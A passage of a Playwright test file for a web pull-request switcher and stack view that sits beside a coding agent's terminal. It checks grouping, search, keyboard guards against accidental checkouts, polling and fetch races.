  assert.equal(await link.getAttribute('target'), '_blank');

  const sent = fresh.waitForResponse('**/api/pr/switch');
  await fresh.locator('#pr-body .pr-row', { hasText: '#14' }).locator('.pr-go').click();
  await sent;
  assert.deepEqual(switched, [`${REPO}/pull/14`]);
  await fresh.close();
});

// A branch with a pull request into its fork's main and another into the
// parent: the switcher leads with both in a group of their own, the parent's
// named by its repository, with the stack under the one here; picking one of
// them shows it and checks nothing out, where every other option is still the
// checkout. With one pull request on the branch there is no group.
test('a branch with two pull requests gets an "On this branch" group, and a pick there is a choose', { skip }, async () => {
  const theirs = { number: 12, title: 'Into the parent', url: 'https://github.com/upstream/heal-vlmd-AI-pipeline/pull/12', state: 'OPEN',
    isDraft: true, headRefName: 'topic', baseRefName: 'main', repo: 'upstream/heal-vlmd-AI-pipeline',
    headRepo: 'heal-data-stewards/heal-vlmd-AI-pipeline', headOwner: 'heal-data-stewards', isCrossRepository: true };
  const two = { ...status, repos: [...status.repos, 'upstream/heal-vlmd-AI-pipeline'], branchPrs: [...status.branchPrs, theirs] };
  const fresh = await newPage({ prs: STACK, st: two });
  await fresh.waitForSelector('#pr-switch[data-listed][data-rows="4"]');
  await openPicker(fresh, 'pr-switch');
  const groups = `${popOf('pr-switch')} .picker-group`;
  assert.deepEqual(await fresh.$$eval(groups, (gs) => gs.map((g) => [g.getAttribute('role'), g.getAttribute('aria-label')])), [['group', 'On this branch']]);
  assert.deepEqual(await fresh.$$eval(`${groups} [role=option]`, (rs) => rs.map((r) =>
    `${'  '.repeat(Number(r.dataset.depth ?? 0))}${r.querySelector('.picker-text').textContent}`)), [
    '#12 A fixture pull request',
    '  └ #13 (draft) Built on the fixture',
    '    └ #14 Built on that',
    'upstream/heal-vlmd-AI-pipeline#12 (draft) Into the parent',
  ]);
  // The rest of the list, without the ones the group took.
  assert.equal(await fresh.locator(`${popOf('pr-switch')} .picker-list > [role=option]`).count(), 0);
  assert.equal(await fresh.locator(`${popOf('pr-switch')} [aria-current=true]`).getAttribute('data-key'), pr.url);
  await fresh.keyboard.press('Escape');

  const chosen = [];
  const switched = [];
  await fresh.route('**/api/pr/switch', (r) => { switched.push(r.request().postDataJSON().url); return r.fulfill({ json: two }); });
  await fresh.route('**/api/pr/choose', (r) => {
    chosen.push(r.request().postDataJSON().url);
    return r.fulfill({ json: { ...two, pr: { ...pr, ...theirs, files: pr.files } } });
  });
  // A file open in the diff pane: the two share a head, not a base, so the
  // pick is a new patch for it even though headRefOid has not moved.
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="app.tsx"] .path').click();
  await fresh.waitForSelector('#diff h1');
  const repatched = fresh.waitForRequest('**/api/diff');
  const sent = fresh.waitForResponse('**/api/pr/choose');
  await pickRow(fresh, 'pr-switch', theirs.url);
  await sent;
  assert.equal((await repatched).postDataJSON().path, 'app.tsx');
  assert.deepEqual(chosen, [theirs.url]);
  assert.deepEqual(switched, []);
  await fresh.waitForSelector('#toast:not([hidden])');
  assert.match(await fresh.textContent('#toast'), /^Showing upstream\/heal-vlmd-AI-pipeline#12 for topic\./);
  // The pane followed: the parent's pull request, its head labelled as from here.
  assert.equal(await fresh.locator('#pr-head .pr-title').textContent(), 'Into the parent');
  assert.equal(await fresh.locator('#pr-head .pr-state span:not(.badge)').first().textContent(), 'topic → upstream:main');
  // A stacked one is still the checkout.
  const go = fresh.waitForResponse('**/api/pr/switch');
  await pickRow(fresh, 'pr-switch', `${REPO}/pull/14`);
  await go;
  assert.deepEqual(switched, [`${REPO}/pull/14`]);
  await fresh.close();

  // One pull request on the branch: the list as it always was.
  const one = await newPage({ prs: STACK });
  await one.waitForSelector('#pr-switch[data-listed]');
  await openPicker(one, 'pr-switch');
  assert.equal(await one.locator(`${popOf('pr-switch')} .picker-group`).count(), 0);
  assert.equal(await one.locator(`${popOf('pr-switch')} .picker-list > [role=option]`).count(), 3);
  await one.close();

  // And none, with more than one repository looked in: the note says where.
  const none = await newPage({ prs: STACK, st: { ...two, pr: null, branchPrs: [] }, ready: '#pr-head .pr-branch-name' });
  assert.equal(await none.locator('#pr-head .pr-note').textContent(),
    'No pull request for topic in heal-data-stewards/heal-vlmd-AI-pipeline or upstream/heal-vlmd-AI-pipeline yet.');
  await none.close();

  // The one picked gone by the time the server looks: no pull request in the
  // answer, which the toast says rather than throwing on.
  const gone = await newPage({ prs: STACK, st: two });
  await gone.waitForSelector('#pr-switch[data-listed][data-rows="4"]');
  await gone.route('**/api/pr/choose', (r) => r.fulfill({ json: { ...two, pr: null, branchPrs: [] } }));
  await pickRow(gone, 'pr-switch', theirs.url);
  await gone.waitForSelector('#toast:not([hidden])');
  assert.equal(await gone.textContent('#toast'), 'That pull request is gone; topic has none to show.');
  await gone.close();
});

// A pick in the group needs no checkout, so a dirty tree leaves the switcher
// up beside Commit, the group's own enabled and everything else disabled.
// Without a group the Commit button replaces it, as it always did.
test('a dirty tree keeps a switcher that has the group, with only its own picks enabled', { skip }, async () => {
  const theirs = { number: 12, title: 'Into the parent', url: 'https://github.com/upstream/heal-vlmd-AI-pipeline/pull/12', state: 'OPEN',
    isDraft: false, headRefName: 'topic', baseRefName: 'main', repo: 'upstream/heal-vlmd-AI-pipeline',
    headRepo: 'heal-data-stewards/heal-vlmd-AI-pipeline', headOwner: 'heal-data-stewards', isCrossRepository: true };
  const dirty = { ...status, dirtyFiles: ['README.md'], branchPrs: [...status.branchPrs, theirs] };
  const fresh = await newPage({ prs: STACK, st: dirty });
  await fresh.waitForSelector('#pr-switch[data-listed][data-rows="4"]');
  assert.equal(await fresh.$eval('#pr-switch', (s) => s.hidden), false);
  assert.equal(await fresh.$eval('#pr-commit', (b) => b.hidden), false);
  const ables = async () => {
    await openPicker(fresh, 'pr-switch');
    return fresh.$$eval(`${popOf('pr-switch')} [role=option]`, (rs) => rs.map((r) => [r.dataset.key.replace(/.*\//, ''), r.getAttribute('aria-disabled') === 'true']));
  };
  assert.deepEqual(await ables(), [['12', false], ['13', true], ['14', true], ['12', false]]);
  const chosen = [];
  const switched = [];
  await fresh.route('**/api/pr/switch', (r) => { switched.push(r.request().postDataJSON()); return r.fulfill({ json: dirty }); });
  await fresh.route('**/api/pr/choose', (r) => { chosen.push(r.request().postDataJSON().url); return r.fulfill({ json: dirty }); });
  // A disabled row is no pick, by a click or by Enter: the arrows step over it.
  await fresh.locator(`${popOf('pr-switch')} [data-key="${REPO}/pull/14"]`).click({ force: true });
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), true, 'the click picked nothing');
  await fresh.keyboard.press('ArrowDown');
  assert.equal(await fresh.locator(`${popOf('pr-switch')} [aria-selected=true]`).getAttribute('data-key'), theirs.url, 'past #13 and #14');
  // Nor is the row a typed number adds for one the list lacks.
  await fresh.locator(`${popOf('pr-switch')} .picker-search`).fill('99');
  assert.deepEqual(await ables(), [['#99', true]]);
  await fresh.keyboard.press('Enter');
  await fresh.locator(`${popOf('pr-switch')} .picker-search`).fill('');
  const sent = fresh.waitForResponse('**/api/pr/choose');
  await pickRow(fresh, 'pr-switch', theirs.url);
  await sent;
  assert.deepEqual(chosen, [theirs.url]);
  assert.deepEqual(switched, []);
  // Clean again on the next poll: every row back.
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...dirty, dirtyFiles: [] } }));
  await fresh.click('#pr-refresh');
  await fresh.waitForFunction(() => document.getElementById('pr-commit').hidden);
  assert.deepEqual((await ables()).map(([, off]) => off), [false, false, false, false]);
  await fresh.close();

  const plain = await newPage({ prs: STACK, st: { ...status, dirtyFiles: ['README.md'] } });
  await plain.waitForFunction(() => !document.getElementById('pr-commit').hidden);
  assert.equal(await plain.$eval('#pr-switch', (s) => s.hidden), true);
  // And Alt+. says why it opened nothing -- from the page: in the terminal,
  // with no switcher to open, the key is the agent's.
  await plain.evaluate(() => document.activeElement.blur());
  await plain.keyboard.press('Alt+Period');
  await plain.locator('#toast.bad', { hasText: 'Commit or stash your changes first' }).waitFor();
  assert.equal(await isPickerOpen(plain, 'pr-switch'), false);
  await plain.close();
});

// What the picker is for: finding one pull request among many. A number, with
// or without its #, finds by number, the exact one first; other text is every
// word, in the title, the branch or the repository. Enter checks out the
// highlighted one, and the focus goes back to where it was.
test('typing a number or some of a title in the switcher finds the pull request, and Enter checks it out', { skip }, async () => {
  const many = [...STACK,
    { number: 1, title: 'The first one', headRefName: 'first', baseRefName: 'main', isDraft: false, url: `${REPO}/pull/1` },
    { number: 140, title: 'Colour 13 files', headRefName: 'colour-files', baseRefName: 'main', isDraft: false, url: `${REPO}/pull/140` }];
  const fresh = await newPage({ prs: many });
  const switched = [];
  await fresh.route('**/api/pr/switch', (r) => { switched.push(r.request().postDataJSON()); return r.fulfill({ json: status }); });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  await openPicker(fresh, 'pr-switch');
  const search = fresh.locator(`${popOf('pr-switch')} .picker-search`);
  const rows = () => switcherLabels(fresh, { keep: true });
  await search.fill('14');
  assert.deepEqual(await rows(), ['#14 Built on that', '#140 Colour 13 files'], 'the exact number, then the ones that start with it');
  await search.fill('#13');
  assert.deepEqual(await rows(), ['#13 (draft) Built on the fixture', '#140 Colour 13 files'], 'then anything else the digits are in; flat, with no indent');
  await search.fill('1');
  assert.deepEqual(await rows(), ['#1 The first one', '#12 A fixture pull request', '#13 (draft) Built on the fixture', '#14 Built on that', '#140 Colour 13 files']);
  await search.fill('BUILT that');
  assert.deepEqual(await rows(), ['#14 Built on that'], 'every word, in any case');
  await search.fill('colour-files');
  assert.deepEqual(await rows(), ['#140 Colour 13 files'], 'by its branch');
  await search.fill('nothing is called this');
  assert.equal(await fresh.locator(`${popOf('pr-switch')} .picker-none`).textContent(), 'no open pull request matches');
  await search.fill('14');
  assert.deepEqual(switched, [], 'typing checked nothing out');
  const sent = fresh.waitForResponse('**/api/pr/switch');
  await fresh.keyboard.press('Enter');
  await sent;
  assert.deepEqual(switched, [{ url: `${REPO}/pull/14` }]);
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), false);
  await fresh.close();
});

// The list is the open pull requests, and the one wanted may be merged or
// closed, or opened since the list was read. A whole number no row has is
// offered as a checkout by number, which the server looks up.
test('a number the switcher\'s list lacks is offered as a checkout by number', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  const switched = [];
  await fresh.route('**/api/pr/switch', (r) => {
    switched.push(r.request().postDataJSON());
    return switched.length === 1 ? r.fulfill({ status: 500, json: { error: 'there is no pull request 99' } }) : r.fulfill({ json: status });
  });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  await openPicker(fresh, 'pr-switch');
  const search = fresh.locator(`${popOf('pr-switch')} .picker-search`);
  await search.fill('1');
  assert.deepEqual(await switcherLabels(fresh, { keep: true }),
    ['#12 A fixture pull request', '#13 (draft) Built on the fixture', '#14 Built on that', 'Check out #1 (not in the open list)'], 'last, under the ones the digit finds');
  await search.fill('12');
  assert.deepEqual(await switcherLabels(fresh, { keep: true }), ['#12 A fixture pull request'], 'not for a number the list has');
  for (const not of ['0', '12a', '1.5', '-3']) {
    await search.fill(not);
    assert.equal(await fresh.locator(`${popOf('pr-switch')} .unlisted`).count(), 0, not);
  }
  await search.fill('#99');
  assert.deepEqual(await switcherLabels(fresh, { keep: true }), ['Check out #99 (not in the open list)']);
  const refused = fresh.waitForResponse('**/api/pr/switch');
  await fresh.keyboard.press('Enter');
  await refused;
  assert.deepEqual(switched, [{ number: 99 }], 'a number, and no URL made up for it');
  await fresh.locator('#toast.bad', { hasText: 'there is no pull request 99' }).waitFor();
  // And one that is there: the pane goes to whatever the server checked out.
  await openPicker(fresh, 'pr-switch');
  await search.fill('7');
  const sent = fresh.waitForResponse('**/api/pr/switch');
  await fresh.locator(`${popOf('pr-switch')} .unlisted`).click();
  await sent;
  assert.deepEqual(switched[1], { number: 7 });
  await fresh.close();
});

// What #188 was about, for the switcher: it was a native select whose change
// ran `gh pr checkout`, and a closed select changes on a bare arrow (Linux and
// Windows) or a letter (everywhere), so a key on its way to the terminal moved
// the session's branch under the coding agent. Nothing guarded it.
test('no key and no wheel on the closed switcher checks anything out, nor does leaving its list', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  let switches = 0;
  await fresh.route('**/api/pr/switch', (r) => { switches += 1; return r.fulfill({ json: status }); });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  await fresh.focus('#pr-switch');
  for (const key of ['b', '1', 'ArrowRight', 'ArrowLeft', 'PageDown', 'PageUp', 'Home', 'End']) {
    await fresh.keyboard.press(key);
    assert.equal(await isPickerOpen(fresh, 'pr-switch'), false, key);
  }
  await fresh.hover('#pr-switch');
  await fresh.mouse.wheel(0, 300);
  // ↓ opens the list, on the pull request on screen, and browsing it is not a pick.
  await fresh.keyboard.press('ArrowDown');
  await fresh.waitForSelector(`${popOf('pr-switch')}:popover-open`);
  const at = () => fresh.locator(`${popOf('pr-switch')} [aria-selected=true]`).getAttribute('data-key');
  assert.equal(await at(), pr.url);
  await fresh.keyboard.press('ArrowDown');
  await fresh.keyboard.press('ArrowDown');
  assert.equal(await at(), `${REPO}/pull/14`);
  await fresh.mouse.wheel(0, 300);
  await fresh.keyboard.type('built');
  await fresh.keyboard.press('Escape');
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), false);
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'pr-switch', 'Escape hands the focus back');
  // A click elsewhere shuts it too, and a click on the button of an open list.
  await openPicker(fresh, 'pr-switch');
  await fresh.locator('#queue-input').click();
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), false);
  await openPicker(fresh, 'pr-switch');
  await fresh.click('#pr-switch');
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), false);
  assert.equal(await fresh.locator('#pr-switch').getAttribute('aria-expanded'), 'false');
  // Enter on the one already checked out is no checkout either.
  await openPicker(fresh, 'pr-switch');
  await fresh.keyboard.press('Enter');
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), false);
  await fresh.waitForTimeout(100);
  assert.equal(switches, 0);
  await fresh.close();
});

// Alt+. from the terminal, where the hands are: the list opens with the caret
// in its search field, and leaving it gives the terminal the focus back, so
// the next key is the agent's again.
test('Alt+. opens the switcher from the terminal, and the focus goes back there', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  await fresh.locator('#term-host').click();
  assert.ok(await fresh.evaluate(() => document.activeElement.matches('.xterm-helper-textarea')));
  await fresh.keyboard.press('Alt+Period');
  await fresh.waitForSelector(`${popOf('pr-switch')}:popover-open`);
  assert.ok(await fresh.evaluate(() => document.activeElement.matches('.picker-search')));
  await fresh.keyboard.press('Escape');
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), false);
  assert.ok(await fresh.evaluate(() => document.activeElement.matches('.xterm-helper-textarea')), 'back in the terminal');
  await fresh.close();
});

// The list behind the tab is not polled, and a PR stacked from the terminal
// after the page loaded would leave the tab saying nothing is stacked here.
// Opening the tab fetches it again; a route added later answers first.
test('opening the Stack tab picks up a PR stacked since the page loaded', { skip }, async () => {
  const fresh = await newPage({ prs: STACK.slice(0, 1) });
  await fresh.route('**/api/prs', (r) => r.fulfill({ json: prsAnswer(STACK) }));
  const tab = fresh.locator('#pr-head .tab', { hasText: 'Stack' });
  assert.equal(await tab.textContent(), 'Stack');
  const fetched = fresh.waitForResponse('**/api/prs');
  await tab.click();
  await fetched;
  await fresh.waitForSelector('#pr-body .pr-into .pr-num');
  assert.deepEqual(await fresh.locator('#pr-body .pr-into > ul > li > .pr-row .pr-num').allTextContents(), ['#13']);
  assert.equal(await fresh.locator('#pr-head .tab', { hasText: 'Stack' }).textContent(), 'Stack (↑2)');
  await fresh.close();
});

// The list once #12 has merged: GitHub retargets #13 at main, so it is no
// longer nested under #12 in the switcher.
const MERGED = [{ ...STACK[1], baseRefName: 'main' }, STACK[2]];
const merged = { ...status, pr: { ...pr, state: 'MERGED' } };
/** Wait for the open switcher to show #13 on its own, as MERGED has it: opens the list. */
const unnested = async (p) => {
  await openPicker(p, 'pr-switch');
  await p.waitForFunction((sel) => { const r = document.querySelector(sel); return r && !r.dataset.depth; }, `${popOf('pr-switch')} [data-key="${REPO}/pull/13"]`);
};

// A list landing while the switcher's list is open brings its rows up to date
// where they are: the list stays open, with what was typed and the caret in
// its field. The native select this replaced closed its dropdown or moved the
// pick when its options were replaced, so the page held them while it had the
// focus -- the one sign it got that the dropdown might be open.
test('an open switcher takes a new list where it is, and stays open', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  await openPicker(fresh, 'pr-switch');
  await fresh.keyboard.press('ArrowDown');
  await fresh.route('**/api/prs', (r) => r.fulfill({ json: prsAnswer(MERGED) }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: merged }));
  // Clicked from script, so the list is not dismissed by the click.
  const landed = fresh.waitForResponse('**/api/prs');
  await fresh.evaluate(() => document.getElementById('pr-refresh').click());
  await landed;
  await fresh.waitForFunction((sel) => !document.querySelector(sel)?.dataset.depth, `${popOf('pr-switch')} [data-key="${REPO}/pull/13"]`);
  assert.equal(await isPickerOpen(fresh, 'pr-switch'), true);
  assert.deepEqual(await switcherLabels(fresh, { keep: true }), [
    '#12 A fixture pull request',
    '#13 (draft) Built on the fixture',
    '  └ #14 Built on that',
  ]);
  assert.equal(await fresh.locator(`${popOf('pr-switch')} [aria-selected=true]`).getAttribute('data-key'), `${REPO}/pull/13`, 'the highlight stays on its row');
  assert.ok(await fresh.evaluate(() => document.activeElement.matches('.picker-search')), 'with the focus still');
  await fresh.close();
});

// The pointer reaching the switcher is a head start on the list; the click
// that follows it and opens the list, within ten seconds of a list landing,
// asks for nothing more. Opened with neither, by Alt+., it asks as it opens.
test('reaching for the switcher fetches the PR list, and a click right after does not', { skip }, async () => {
  const fresh = await newPage({ prs: STACK, clock: true });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  let lists = 0;
  fresh.on('request', (q) => { if (q.url().endsWith('/api/prs')) lists++; });
  await fresh.hover('#pr-switch');
  await fresh.waitForTimeout(200);
  assert.equal(lists, 0, 'the page load\'s list is fresh');
  await fresh.mouse.move(0, 0);
  await fresh.clock.fastForward(11_000);
  const landed = fresh.waitForResponse('**/api/prs');
  await fresh.hover('#pr-switch');
  await landed;
  assert.equal(lists, 1, 'hovering fetched it');
  await fresh.focus('#pr-switch');
  await fresh.click('#pr-switch');
  await fresh.waitForTimeout(200);
  assert.equal(lists, 1, 'focusing and opening it just after did not');
  await fresh.keyboard.press('Escape');
  await fresh.mouse.move(0, 0);
  await fresh.evaluate(() => document.activeElement.blur());
  await fresh.clock.fastForward(11_000);
  const opened = fresh.waitForResponse('**/api/prs');
  await fresh.keyboard.press('Alt+Period');
  await opened;
  assert.equal(lists, 2, 'opening it by the shortcut, with no pointer near, fetched it');
  await fresh.close();
});

// A fetch that starts as you reach for the switcher can land after its
// dropdown is open, so the pick after a merge came from the list as it was
// before (#131). The poll
// that sees the PR on screen change fetches it instead -- a merge, a close, or
// another PR in its place -- and one that sees nothing new does not.
const pollCounting = async (p) => {
  let lists = 0;
  p.on('request', (q) => { if (q.url().endsWith('/api/prs')) lists++; });
  const poll = async (st) => {
    if (st) await p.route('**/api/status', (r) => r.fulfill({ json: st }));
    const polled = p.waitForResponse('**/api/status');
    await p.click('#pr-refresh');
    await polled;
    await p.waitForTimeout(300);
    return lists;
  };
  return poll;
};

test('a poll that finds the PR on screen merged fetches the PR list, and no other poll does', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  const poll = await pollCounting(fresh);
  assert.equal(await poll(), 0, 'nothing changed, so no fetch');
  await fresh.route('**/api/prs', (r) => r.fulfill({ json: prsAnswer(MERGED) }));
  assert.equal(await poll(merged), 1, 'the merge fetched the list');
  // #12 stays, as the PR on screen, but #13 is no longer built on it.
  assert.deepEqual(await switcherLabels(fresh), [
    '#12 A fixture pull request',
    '#13 (draft) Built on the fixture',
    '  └ #14 Built on that',
  ]);
  assert.equal(await poll(), 1, 'still merged is not a change');
  await fresh.close();
});

test('a poll that finds the PR on screen closed, or another PR in its place, fetches the PR list', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  const poll = await pollCounting(fresh);
  assert.equal(await poll({ ...status, pr: { ...pr, state: 'CLOSED' } }), 1, 'closed');
  assert.equal(await poll({ ...status, pr: { ...pr, state: 'OPEN' } }), 2, 'reopened');
  // Closed and replaced from the terminal: same branch, a new number.
  assert.equal(await poll({ ...status, pr: { ...pr, number: 15, url: `${REPO}/pull/15` } }), 3, 'a new PR on the branch');
  await fresh.close();

  // A PR opened on a branch that had none.
  const bare = await newPage({ prs: STACK, st: { ...status, pr: null }, ready: '#pr-head .pr-branch-name' });
  const pollBare = await pollCounting(bare);
  assert.equal(await pollBare(), 0, 'still no PR is not a change');
  assert.equal(await pollBare(status), 1, 'a PR opened on the branch');
  await bare.close();
});

// `gh pr list` can take seconds. A fetch from before the merge that lands after
// the one the merge asked for would put the old nesting back, and nothing
// would fetch the list again.
test('a PR list that lands after a later fetch was asked for is dropped', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  let held;
  await fresh.route('**/api/prs', (r) => { held = r; });
  const asked = fresh.waitForRequest('**/api/prs');
  await fresh.locator('#pr-head .tab', { hasText: 'Stack' }).click();
  await asked;
  await fresh.route('**/api/prs', (r) => r.fulfill({ json: prsAnswer(MERGED) }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: merged }));
  await fresh.click('#pr-refresh');
  await unnested(fresh);
  const late = fresh.waitForResponse('**/api/prs');
  await held.fulfill({ json: prsAnswer(STACK) });
  await late;
  await fresh.waitForTimeout(200);
  assert.deepEqual(await switcherLabels(fresh), [
    '#12 A fixture pull request',
    '#13 (draft) Built on the fixture',
    '  └ #14 Built on that',
  ]);
  await fresh.close();
});

// Coming back to the tab within ten seconds of a poll skipped the poll, so a
// merge made in another tab in that time waited for the minute's poll. It is
// put off to the ten-second mark instead; later than that, it runs at once.
test('coming back to the tab polls, ten seconds after the last poll at the soonest', { skip }, async () => {
  const fresh = await newPage({ clock: true, init: () => {
    Object.defineProperty(document, 'visibilityState', { get: () => (window.hidden_ ? 'hidden' : 'visible') });
  } });
  let polls = 0;
  fresh.on('request', (q) => { if (q.url().endsWith('/api/status')) polls++; });
  const away = (hidden) => fresh.evaluate((h) => {
    window.hidden_ = h;
    document.dispatchEvent(new Event('visibilitychange'));
  }, hidden);
  await away(true);
  await away(false);
  await fresh.waitForTimeout(200);
  assert.equal(polls, 0, 'not straight after the page load\'s poll');
  const polled = fresh.waitForResponse('**/api/status');
  await fresh.clock.fastForward(10_000);
  await polled;
  assert.equal(polls, 1, 'but at the ten-second mark');
  await fresh.clock.fastForward(11_000);
  await away(true);
  const again = fresh.waitForResponse('**/api/status');
  await away(false);
  await again;
  assert.equal(polls, 2, 'and at once when the last poll is older than that');
  await fresh.close();
});

// The switcher's console lines are for chasing a failure that leaves nothing
// on screen, and cost a join over every open PR on each fetch, so they are
// written only with the preference on.
test('the console lines are off unless prcoder:debug is on', { skip }, async () => {
  const lines = async (init) => {
    const p = await newPage({ prs: STACK, init });
    const seen = [];
    p.on('console', (m) => { if (m.text().startsWith('[prcoder]')) seen.push(m.text()); });
    await p.waitForSelector('#pr-switch[data-listed]');
    const fetched = p.waitForResponse('**/api/prs');
    await p.locator('#pr-head .tab', { hasText: 'Stack' }).click();
    await fetched;
    await p.waitForTimeout(100);
    await p.close();
    return seen;
  };
  assert.deepEqual(await lines(null), []);
  const on = await lines(() => localStorage.setItem('prcoder:debug', 'on'));
  assert.ok(on.includes('[prcoder] PR list landed: 12,13,14'), on.join('\n'));
});

// A merge seen by a poll and the Stack tab opened a moment later were two whole
// `gh pr list` calls, one behind the other on the server's lock. The tab joins
// the fetch in flight; only a trigger that knows the list changed starts one.
test('opening the Stack tab while a PR list fetch is out joins it', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  let lists = 0;
  fresh.on('request', (q) => { if (q.url().endsWith('/api/prs')) lists++; });
  let held;
  await fresh.route('**/api/prs', (r) => { held = r; });
  await fresh.route('**/api/status', (r) => r.fulfill({ json: merged }));
  const asked = fresh.waitForRequest('**/api/prs');
  await fresh.click('#pr-refresh');
  await asked;
  await fresh.locator('#pr-head .tab', { hasText: 'Stack' }).click();
  await fresh.waitForTimeout(300);
  assert.equal(lists, 1, 'the tab joined the fetch the merge asked for');
  await held.fulfill({ json: prsAnswer(MERGED) });
  await unnested(fresh);
  await fresh.keyboard.press('Escape');
  assert.deepEqual(await fresh.locator('#pr-body .pr-into .pr-num').allTextContents(), [], 'nothing is built on #12 now');
  await fresh.close();
});

// Opening the tab fetches the list, and gh can fail. The list it had is still
// the best it knows; an empty one in its place said "Nothing is stacked" over
// the rows it had just shown.
test('a failed fetch on opening the Stack tab keeps the rows it had', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  const tab = fresh.locator('#pr-head .tab', { hasText: 'Stack' });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  await fresh.route('**/api/prs', (r) => r.abort());
  const failed = fresh.waitForEvent('requestfailed', (q) => q.url().endsWith('/api/prs'));
  await tab.click();
  await failed;
  await fresh.waitForTimeout(100);
  assert.deepEqual(await fresh.locator('#pr-body .pr-into > ul > li > .pr-row .pr-num').allTextContents(), ['#13']);
  assert.equal(await tab.textContent(), 'Stack (↑2)');
  assert.equal(await fresh.locator('#pr-switch').getAttribute('data-rows'), '3', 'the switcher kept its rows');
  await fresh.close();
});

// A pull request whose head is in a fork no remote names says so in its state
// row, the way GitHub writes it, and the base stays bare in origin's own
// repository; one from a remote this clone names carries the remote's name.
test('the state row labels a side that is in another repository', { skip }, async () => {
  const forked = { ...status, pr: { ...pr, isCrossRepository: true, headRepo: 'someone/heal-vlmd-AI-pipeline', headOwner: 'someone' } };
  const p = await newPage({ st: forked });
  const arrow = (pg) => pg.locator('#pr-head .pr-state span:not(.badge)').first().textContent();
  assert.equal(await arrow(p), 'someone:topic → main');
  await p.close();
  const named = { ...forked, remotes: { ...status.remotes, 'someone/heal-vlmd-AI-pipeline': 'theirs' } };
  const q = await newPage({ st: named });
  assert.equal(await arrow(q), 'theirs:topic → main');
  await q.close();
  // Within origin's repository, as it always read.
  const r = await newPage();
  assert.equal(await arrow(r), 'topic → main');
  await r.close();
});

// #93: the Stack tab of a pull request that is itself stacked shows what it is
// built on too, with this one marked and nothing to switch to where you are.
test('a stacked PR shows the stack under it in its Stack tab and its head', { skip }, async () => {
  const on13 = { ...status, branch: 'topic-2', pr: { ...pr, number: 13, title: STACK[1].title, headRefName: 'topic-2', baseRefName: 'topic', url: STACK[1].url } };
  const fresh = await newPage({ prs: STACK, st: on13 });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  const tab = fresh.locator('#pr-head .tab', { hasText: 'Stack' });
  assert.equal(await tab.textContent(), 'Stack (↓1 ↑1)');
  // The switcher's mark counts as the tab does: one under, this one, one on it.
  assert.deepEqual(await stackBars(fresh), ['ground', 'under', 'here', 'over']);
  assert.equal(await fresh.locator('#pr-switch').getAttribute('aria-label'),
    `pull request: #13 (draft) ${STACK[1].title}, ↓1 under, ↑1 built on, from main`);
  assert.equal(await fresh.locator('#pr-head .pr-state a').textContent(), '#12');
  assert.equal(await fresh.locator('#pr-head .pr-state a').getAttribute('href'), pr.url);
  await tab.click();
  assert.equal(await fresh.locator('#pr-body .pr-into-label').textContent(),
    'The stack PR #13 (branch topic-2) is in, from main.');
  assert.deepEqual(await fresh.locator('#pr-body .pr-into > ul > li > .pr-row .pr-num').allTextContents(), ['#12']);
  assert.deepEqual(await fresh.locator('#pr-body .pr-row.here .pr-num').allTextContents(), ['#13']);
  assert.deepEqual(await fresh.locator('#pr-body li[aria-current="true"] > .pr-row .pr-num').allTextContents(), ['#13']);
  assert.equal(await fresh.locator('#pr-body .pr-row.here .pr-go').count(), 0);
  assert.deepEqual(await fresh.locator('#pr-body .pr-into ul ul ul .pr-num').allTextContents(), ['#14']);
  await fresh.close();
});

// A pull request on a branch that has none of its own: the mark is drawn in
// the header, which is there before any tab is opened, so the header asks git
// what that branch is built on, and the ground appears when git has said.
test('the stack mark asks git about a bare branch under its pull request, and draws the ground once told', { skip }, async () => {
  const onBare = [{ number: 16, title: 'On a merged branch', headRefName: 'on-merged', baseRefName: 'merged-topic', isDraft: false, url: `${REPO}/pull/16` }];
  const st = { ...status, branch: 'on-merged', pr: { ...pr, number: 16, title: onBare[0].title, headRefName: 'on-merged', baseRefName: 'merged-topic', url: onBare[0].url } };
  const untold = await newPage({ prs: onBare, st });
  await untold.waitForSelector('#pr-switch[data-listed] .stack-mark');
  assert.deepEqual(await stackBars(untold), ['bare', 'here']);
  // `belowAsked` is set in the route handler, which runs in Node after the
  // paint that drew the mark sent the ask, so the mark can be there first.
  // The stub aborts, so nothing on the page changes to wait for: poll here.
  for (let i = 0; i < 40 && !untold.belowAsked; i++) await untold.waitForTimeout(50);
  assert.equal(untold.belowAsked?.branch, 'merged-topic', 'the header asked git about the bare branch');
  await untold.close();

  const told = await newPage({ prs: onBare, st, below: { branch: 'merged-topic', names: [], toDefault: true } });
  await told.waitForSelector('#pr-switch .stack-mark .ground');
  assert.deepEqual(await stackBars(told), ['ground', 'bare', 'here']);
  assert.equal(await told.locator('#pr-switch .stack-mark').getAttribute('title'),
    'Stack: 1 branch with no pull request under, from main');
  await told.close();
});

// A branch with no PR has no base on GitHub, so the pane asks git -- sending
